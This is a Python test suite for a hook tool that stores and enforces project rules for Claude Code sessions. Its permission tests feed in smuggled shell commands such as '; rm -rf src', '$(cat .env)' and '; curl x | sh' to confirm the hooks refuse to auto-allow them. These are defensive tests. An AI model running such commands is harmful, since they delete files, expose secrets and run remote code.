"""The six jobs, driven through recorded hook inputs (tests/fixtures/hooks.jsonl) in a temp git project.

Hooks run in-process; `immune add` runs through the real launcher, the way Claude calls it.
IMMUNE_NOW fakes the clock.
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "solution", "lib"))
from immune import hooks, ledger, sense  # noqa: E402

LAUNCHER = os.path.join(ROOT, "solution", "bin", "immune")
RECORDED = {}
for _line in open(os.path.join(ROOT, "tests", "fixtures", "hooks.jsonl")):
    _rec = json.loads(_line)
    RECORDED.setdefault(_rec["event"], _rec["input"])


def sh(cwd, *cmd):
    return subprocess.run(cmd, cwd=cwd, capture_output=True, text=True, check=True).stdout


class Job(unittest.TestCase):
    def setUp(self):
        self.p = tempfile.mkdtemp(prefix="immune-job-")
        sh(self.p, "git", "init", "-q", "-b", "main")
        sh(self.p, "git", "config", "user.email", "t@example.test")
        sh(self.p, "git", "config", "user.name", "T")
        self.write("README.md", "# demo\n")
        self.commit("init")
        self.sid = "sess-1"
        os.environ.pop("IMMUNE_NOW", None)
        os.environ["CLAUDE_PROJECT_DIR"] = self.p

    def tearDown(self):
        os.environ.pop("CLAUDE_PROJECT_DIR", None)
        os.environ.pop("IMMUNE_NOW", None)

    def write(self, rel, text):
        target = os.path.join(self.p, rel)
        os.makedirs(os.path.dirname(target), exist_ok=True)
        with open(target, "w") as f:
            f.write(text)

    def read(self, rel):
        return ledger.read(os.path.join(self.p, rel))

    def commit(self, msg):
        sh(self.p, "git", "add", "-A")
        sh(self.p, "git", "commit", "-qm", msg)

    def hook(self, event, **fields):
        data = dict(RECORDED[event], cwd=self.p, session_id=self.sid, **fields)
        return hooks.HANDLERS[event](self.p, self.sid, data)

    def ctx(self, out):
        return ((out or {}).get("hookSpecificOutput") or {}).get("additionalContext", "")

    def add(self, *args, ok=True):
        env = {k: v for k, v in os.environ.items() if k != "CLAUDE_PROJECT_DIR"}
        res = subprocess.run([LAUNCHER, "add", *args], cwd=self.p, capture_output=True, text=True, env=env)
        if ok:
            self.assertEqual(res.returncode, 0, res.stderr)
        return res.stdout + res.stderr

    def bash(self, cmd, stdout=""):
        self.hook("PreToolUse", tool_name="Bash", tool_input={"command": cmd})
        return self.hook("PostToolUse", tool_name="Bash", tool_input={"command": cmd},
                         tool_response={"stdout": stdout, "stderr": ""})

    def rulings(self, status="active"):
        return [r for r in ledger.load(self.p).values() if r["status"] == status]


class Remember(Job):
    def test_T1_decision_recalled_next_session(self):
        self.hook("SessionStart")
        self.add("--text", "Money is stored as integer cents.", "--why", "float rounding broke invoices",
                 "--who", "the user", "--quote", "we keep money in cents, floats broke invoices")
        self.sid = "sess-2"
        out = self.hook("SessionStart")
        self.assertIn("immune add", self.ctx(out))
        md = self.read("CLAUDE.md")
        self.assertIn("Money is stored as integer cents. (why: float rounding broke invoices; the user, ", md)
        r = self.rulings()[0]
        self.assertEqual(r["source"]["quote"], "we keep money in cents, floats broke invoices")

    def test_T2_attributed_to_named_person(self):
        self.add("--text", "Round invoice totals half-up.", "--why", "the auditors require it",
                 "--who", "Maria (finance) via the user")
        self.assertIn("Maria (finance) via the user", self.read("CLAUDE.md"))
        self.assertIn("Maria (finance) via the user said so", self.read(".immune/CASEBOOK.md"))

    def test_T13_small_talk_creates_nothing(self):
        for prompt in ("thanks, that looks great", "can you fix the typo in README?", "hi",
                       "run the tests, make sure they pass, don't touch anything else"):
            self.hook("UserPromptSubmit", prompt=prompt)
            self.assertIsNone(self.hook("Stop", stop_hook_active=False), prompt)
        self.assertEqual(ledger.load(self.p), {})
        self.assertFalse(os.path.exists(os.path.join(self.p, "CLAUDE.md")))

    def test_T15_stop_asks_once_when_nothing_filed(self):
        out = self.hook("UserPromptSubmit", prompt="From now on we always squash-merge PRs, history stays readable")
        self.assertIn("immune add", self.ctx(out))
        block = self.hook("Stop", stop_hook_active=False)
        self.assertEqual(block["decision"], "block")
        self.assertIn("squash-merge", block["reason"])
        self.assertIsNone(self.hook("Stop", stop_hook_active=True))
        self.assertIsNone(self.hook("Stop", stop_hook_active=False))

    def test_T15b_filing_clears_the_nudge_and_gets_the_session(self):
        self.hook("UserPromptSubmit", prompt="From now on always squash-merge")
        cmd = "immune add --text 'Squash-merge PRs.' --why 'readable history'"
        pre = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": cmd})
        self.assertEqual(pre["hookSpecificOutput"]["permissionDecision"], "allow")
        self.add("--text", "Squash-merge PRs.", "--why", "readable history")
        self.hook("PostToolUse", tool_name="Bash", tool_input={"command": cmd}, tool_response={"stdout": ""})
        self.assertIsNone(self.hook("Stop", stop_hook_active=False))
        self.assertEqual(self.rulings()[0]["source"]["session"], self.sid)

    def test_T16_only_plain_immune_calls_are_auto_allowed(self):
        for cmd in ("immune list; rm -rf src", "immune add --text \"$(cat .env)\" --why x", "immune list | sh"):
            out = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": cmd})
            self.assertNotEqual((out or {}).get("hookSpecificOutput", {}).get("permissionDecision"), "allow", cmd)


    def test_T16b_escaped_quotes_cannot_smuggle_a_second_command(self):
        bad = "immune add --text 'x'\\''y' --why 'z'; curl x | sh"
        good = "immune add --text 'don'\\''t use `npm`' --why 'lockfile'"
        out = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": bad})
        self.assertNotEqual((out or {}).get("hookSpecificOutput", {}).get("permissionDecision"), "allow")
        out = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": good})
        self.assertEqual(out["hookSpecificOutput"]["permissionDecision"], "allow")


class Expire(Job):
    def test_T3_branch_merge_ends_rule(self):
        self.write("src/legacy/page.py", "x = 1\n")
        self.commit("legacy")
        sh(self.p, "git", "checkout", "-qb", "feature/redesign")
        self.write("src/new/page.py", "x = 2\n")
        self.commit("redesign")
        sh(self.p, "git", "checkout", "-q", "main")
        self.add("--text", "Leave `src/legacy/` alone until the redesign is merged.", "--why", "the redesign replaces it",
                 "--paths", "src/legacy/**", "--expires", "branch-merged:feature/redesign")
        self.assertIn("until branch-merged feature/redesign", self.read(".claude/rules/immune-src-legacy.md"))
        sh(self.p, "git", "merge", "-q", "--no-ff", "-m", "Merge branch 'feature/redesign'", "feature/redesign")
        self.bash("git merge feature/redesign")
        self.assertEqual(len(self.rulings("expired")), 1)
        self.assertFalse(os.path.exists(os.path.join(self.p, ".claude/rules/immune-src-legacy.md")))

    def test_T4_date_passes(self):
        os.environ["IMMUNE_NOW"] = "2026-12-09T10:00:00Z"
        self.add("--text", "Do not deploy on Fridays during the freeze.", "--why", "release freeze",
                 "--expires", "date-passed:2026-12-10")
        self.hook("SessionStart")
        self.assertIn("release freeze", self.read("CLAUDE.md"))
        os.environ["IMMUNE_NOW"] = "2026-12-11T09:00:00Z"
        out = self.hook("SessionStart")
        self.assertIn("expired", self.ctx(out))
        self.assertNotIn("release freeze", self.read("CLAUDE.md"))

    def test_T5_renamed_script_is_replaced_not_contradicted(self):
        self.write("package.json", json.dumps({"scripts": {"test:unit": "jest", "build": "tsc"}}))
        self.commit("pkg")
        self.add("--text", "Run unit tests with `npm run test:unit`.", "--why", "the plain test script is e2e")
        self.write("package.json", json.dumps({"scripts": {"test:units": "jest", "build": "tsc"}}))
        self.hook("PostToolUse", tool_name="Edit", tool_input={"file_path": os.path.join(self.p, "package.json")})
        md = self.read("CLAUDE.md")
        self.assertIn("`npm run test:units`", md)
        self.assertNotIn("`npm run test:unit`", md)
        self.assertEqual(len(self.rulings()), 1)

    def test_T5b_gone_script_without_match_is_flagged(self):
        self.write("package.json", json.dumps({"scripts": {"lint": "eslint"}}))
        self.add("--text", "Check style with `npm run lint`.", "--why", "CI runs it")
        self.write("package.json", json.dumps({"scripts": {"build": "tsc"}}))
        out = self.hook("SessionStart")
        self.assertIn("looks stale", self.ctx(out))
        self.assertNotIn("npm run lint", self.read("CLAUDE.md"))


class Scope(Job):
    def test_T6_path_rule_only_where_it_belongs(self):
        self.add("--text", "Amounts are integer cents.", "--why", "rounding", "--paths", "src/billing/**")
        miss = self.hook("PreToolUse", tool_name="Edit", tool_input={"file_path": os.path.join(self.p, "src/app.py")})
        self.assertNotIn("integer cents", self.ctx(miss))
        hit = self.hook("PreToolUse", tool_name="Edit", tool_input={"file_path": os.path.join(self.p, "src/billing/pay.py")})
        self.assertIn("integer cents", self.ctx(hit))
        again = self.hook("PreToolUse", tool_name="Read", tool_input={"file_path": os.path.join(self.p, "src/billing/x.py")})
        self.assertNotIn("integer cents", self.ctx(again))
        self.assertNotIn("integer cents", self.read("CLAUDE.md") if os.path.exists(os.path.join(self.p, "CLAUDE.md")) else "")

    def test_T6b_task_and_tool_scopes(self):
        self.add("--text", "Deploy only from the release branch.", "--why", "main is not tested", "--tasks", "deploy")
        self.add("--text", "Push with --force-with-lease, never plain --force.", "--why", "keeps others' work",
                 "--tools", "git push")
        self.assertIsNone(self.hook("UserPromptSubmit", prompt="fix the typo in the header"))
        self.assertIn("release branch", self.ctx(self.hook("UserPromptSubmit", prompt="please deploy to staging")))
        self.assertNotIn("force-with-lease", self.ctx(self.hook("PreToolUse", tool_name="Bash",
                                                                 tool_input={"command": "git status"})))
        self.assertIn("force-with-lease", self.ctx(self.hook("PreToolUse", tool_name="Bash",
                                                              tool_input={"command": "git push origin main"})))


class Learn(Job):
    def fail(self, cmd, error):
        self.hook("PreToolUse", tool_name="Bash", tool_input={"command": cmd})
        self.hook("PostToolUseFailure", tool_name="Bash", tool_input={"command": cmd}, error=error, is_interrupt=False)

    def test_T7_failure_then_fix_becomes_a_lesson(self):
        self.fail("npm run test:unit", 'Exit code 1\nnpm error Missing script: "test:unit"\nnpm error To see a list run npm run')
        self.bash("make test")
        md = self.read("CLAUDE.md")
        self.assertIn("Use `make test`, not `npm run test:unit`.", md)
        self.assertIn("Missing script", md)
        r = self.rulings()[0]
        self.assertEqual(r["kind"], "antibody")

    def test_T7c_lesson_never_blocks_its_own_fix(self):
        self.fail("npm test", "Exit code 1\nnpm error Missing script: \"test\"")
        self.bash("cd api && npm test")
        for _ in range(2):
            out = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": "cd api && npm test"})
            self.assertNotIn("permissionDecision", (out or {}).get("hookSpecificOutput", {}))

    def test_T7d_failure_hidden_by_a_pipe_is_still_a_lesson(self):
        # Seen live: the pipe makes the call a success, so only PostToolUse fires.
        self.bash("make test 2>&1 | head -50", stdout="make: *** No rule to make target `test'.  Stop.")
        self.bash("ls -la")
        self.bash("make unit 2>&1", stdout="Ran 1 test in 0.000s\n\nOK")
        md = self.read("CLAUDE.md")
        self.assertIn("Use `make unit`, not `make test`.", md)
        self.assertIn("No rule to make target", md)
        self.assertNotIn("exit None", md)

    def test_T7e_failure_hidden_by_an_exit_echo(self):
        self.bash('npm run test:unit; echo "exit: $?"', stdout='npm error Missing script: "test:unit"\nexit: 1')
        self.bash("make unit")
        self.assertIn("Use `make unit`, not `npm run test:unit`.", self.read("CLAUDE.md"))

    def test_T7f_piped_output_that_only_mentions_an_error_is_not_a_failure(self):
        self.bash("git log --oneline | head -5", stdout="abc123 Fix command not found in the deploy script")
        self.bash("cat build.log | tail -3", stdout="sh: foo: command not found")
        self.bash("make unit 2>&1 | tail -5", stdout="Ran 1 test in 0.000s\n\nOK")
        self.bash("git log --stat")
        self.assertEqual(ledger.load(self.p), {})

    def test_T7h_a_piped_command_that_worked_is_not_a_failure(self):
        self.bash("npm install 2>&1 | tail -5", stdout="npm warn EBADENGINE Unsupported engine {\nadded 120 packages")
        self.bash("npm run build")
        self.bash('npm run lint; echo "exit: $?"', stdout="npm error Missing script hint shown in docs\nexit: 0")
        self.bash("npm run lint:fix")
        self.bash('git commit -m "wip; echo x" 2>&1 | tail -1', stdout="[main abc1234] wip; echo x")
        self.assertEqual(ledger.load(self.p), {})
        self.assertEqual(sense.bare('git commit -m "wip; echo x"'), 'git commit -m "wip; echo x"')
        self.assertEqual(sense.bare("make build && echo done"), "make build && echo done")

    def test_T7g_plumbing_is_not_part_of_the_lesson(self):
        self.fail("make test 2>&1", "Exit code 2\nmake: *** No rule to make target `test'.  Stop.")
        self.bash("git status 2>&1")  # shares only the redirection with the failure: not its fix
        self.assertEqual(ledger.load(self.p), {})
        self.bash("make unit 2>/dev/null | tail -20")
        self.assertIn("Use `make unit`, not `make test`.", self.read("CLAUDE.md"))

    def test_T7b_real_test_failure_is_not_a_lesson(self):
        self.fail("pytest tests/", "Exit code 1\nFAILED tests/test_x.py::test_a - assert 1 == 2")
        self.bash("pytest tests/")
        self.bash("pytest tests/ -x")
        self.assertEqual(ledger.load(self.p), {})


class Clean(Job):
    def test_T8_contradiction_overrules_older(self):
        self.add("--text", "Use npm for all scripts.", "--why", "it was the default")
        out = self.add("--text", "Use pnpm, not npm.", "--why", "we moved to a pnpm workspace")
        self.assertIn("replaces", out)
        md = self.read("CLAUDE.md")
        self.assertNotIn("Use npm for all scripts", md)
        self.assertEqual(md.count("pnpm workspace"), 1)
        self.assertEqual(len(self.rulings("overruled")), 1)

    def test_T9_three_duplicates_merge(self):
        self.add("--text", "Use pnpm, not npm.", "--why", "workspace")
        self.add("--text", "use pnpm not npm", "--why", "workspace setup")
        out = self.add("--text", "Use pnpm, not npm!", "--why", "said again")
        self.assertIn("already kept", out)
        self.assertEqual(len(self.rulings()), 1)
        self.assertEqual(self.read("CLAUDE.md").lower().count("pnpm, not npm"), 1)

    def test_T14_adopted_outdated_line_replaced_in_place(self):
        self.write("CLAUDE.md", "# Demo\n\n- Use npm for all scripts.\n- Keep functions small.\n- Keep functions small.\n")
        self.hook("SessionStart")
        self.add("--text", "Use pnpm, not npm.", "--why", "we moved to a pnpm workspace", "--who", "Jonathan")
        md = self.read("CLAUDE.md")
        self.assertNotIn("Use npm for all scripts", md)
        self.assertEqual(md.count("Use pnpm, not npm."), 1)
        self.assertEqual(md.count("Keep functions small."), 1)
        self.assertTrue(md.startswith("# Demo\n\n- Use pnpm, not npm. (why: we moved to a pnpm workspace; Jonathan"))
        self.assertNotIn("immune:start", md)
        self.hook("SessionStart")
        self.assertEqual(self.read("CLAUDE.md"), md)

    def test_T14b_adopted_line_follows_a_rename(self):
        self.write("config/app.yml", "a: 1\n")
        self.write("CLAUDE.md", "# Demo\n\n- Settings live in `config/app.yml`.\n")
        self.commit("cfg")
        self.hook("SessionStart")
        sh(self.p, "git", "mv", "config/app.yml", "config/settings.yml")
        self.commit("rename")
        self.bash("git mv config/app.yml config/settings.yml")
        md = self.read("CLAUDE.md")
        self.assertIn("`config/settings.yml`", md)
        self.assertNotIn("config/app.yml", md)


class Guard(Job):
    def test_T10_second_breach_is_denied(self):
        self.add("--text", "Use pnpm, not npm.", "--why", "the lockfile is pnpm-lock.yaml", "--who", "Jonathan")
        first = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": "npm install"})
        self.assertNotIn("permissionDecision", first["hookSpecificOutput"])
        self.assertIn("WARNING", self.ctx(first))
        second = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": "npm install lodash"})
        reason = second["hookSpecificOutput"]["permissionDecisionReason"]
        self.assertEqual(second["hookSpecificOutput"]["permissionDecision"], "deny")
        rid = self.rulings()[0]["id"]
        for part in (rid, "Jonathan", "pnpm-lock.yaml", "instead: pnpm"):
            self.assertIn(part, reason)

    def test_T11_similar_commands_still_run(self):
        self.add("--text", "Use pnpm, not npm.", "--why", "lockfile")
        for cmd in ("pnpm install", "grep npm package.json", "npx tsc", "echo npm"):
            out = self.hook("PreToolUse", tool_name="Bash", tool_input={"command": cmd})
            self.assertNotIn("WARNING", self.ctx(out), cmd)
        self.assertEqual(self.rulings()[0]["violations"], 0)

    def test_T11b_hands_off_paths_are_guarded(self):
        self.add("--text", "Leave `src/legacy/` alone until the redesign merges.", "--why", "it is being replaced",
                 "--paths", "src/legacy/**")
        edit = {"file_path": os.path.join(self.p, "src/legacy/page.py")}
        self.hook("PreToolUse", tool_name="Edit", tool_input=edit)
        self.assertEqual(self.hook("PreToolUse", tool_name="Edit", tool_input=edit)["hookSpecificOutput"]
                         ["permissionDecision"], "deny")
        ok = self.hook("PreToolUse", tool_name="Read", tool_input=edit)
        self.assertNotIn("permissionDecision", (ok or {}).get("hookSpecificOutput", {}))


class Render(Job):
    def test_overlapping_globs_share_one_rule_file(self):
        self.add("--text", "Amounts are integer cents.", "--why", "rounding", "--paths", "src/billing/**")
        self.add("--text", "Log every refund.", "--why", "audit", "--paths", "src/billing/**/*")
        files = [f for f in os.listdir(os.path.join(self.p, ".claude/rules")) if f.startswith("immune-")]
        self.assertEqual(len(files), 1)
        text = self.read(".claude/rules/" + files[0])
        self.assertIn("integer cents", text)
        self.assertIn("refund", text)


class Secrets(Job):
    def test_plain_env_words_do_not_eat_scopes(self):
        self.write(".env", "APP_NAME=billing\nAPI_TOKEN=plainword\n")
        url = "postgres://u" + ":example" + "@db/x"
        self.write("CLAUDE.md", f"# Demo\nSee ~/notes and {url}\n")
        self.add("--text", "Amounts are integer cents.", "--why", "rounding", "--paths", "src/billing/**")
        r = self.rulings()[0]
        self.assertEqual(r["scope"]["paths"], ["src/billing/**"])
        self.assertIn(url, self.read("CLAUDE.md"))
        self.add("--text", "The plainword token is for staging only.", "--why", "x")
        self.assertIn("The <secret:API_TOKEN> token", self.read("CLAUDE.md"))

    def test_T12_canaries_never_stored(self):
        key = "AK" + "IA" + "FAKECANARY000002"
        env_val = "envCanary-" + "0123456789"
        self.write(".env", f"STRIPE_SECRET={env_val}\n")
        self.hook("UserPromptSubmit", prompt=f"From now on always use key {key} and {env_val} for staging")
        self.hook("PostToolUseFailure", tool_name="Bash", tool_input={"command": f"curl -H 'X: {env_val}' x"},
                  error=f"Exit code 7\ncurl: could not resolve {key}", is_interrupt=False)
        self.add("--text", f"Use {env_val} with {key}", "--why", f"because {key}", "--quote", env_val)
        for folder, _, files in os.walk(os.path.join(self.p, ".immune")):
            for f in files:
                text = ledger.read(os.path.join(folder, f))
                self.assertNotIn(key, text, f)
                self.assertNotIn(env_val, text, f)
        self.assertNotIn(env_val, self.read("CLAUDE.md"))
        self.assertIn("<secret:STRIPE_SECRET>", self.read("CLAUDE.md"))


if __name__ == "__main__":
    unittest.main()
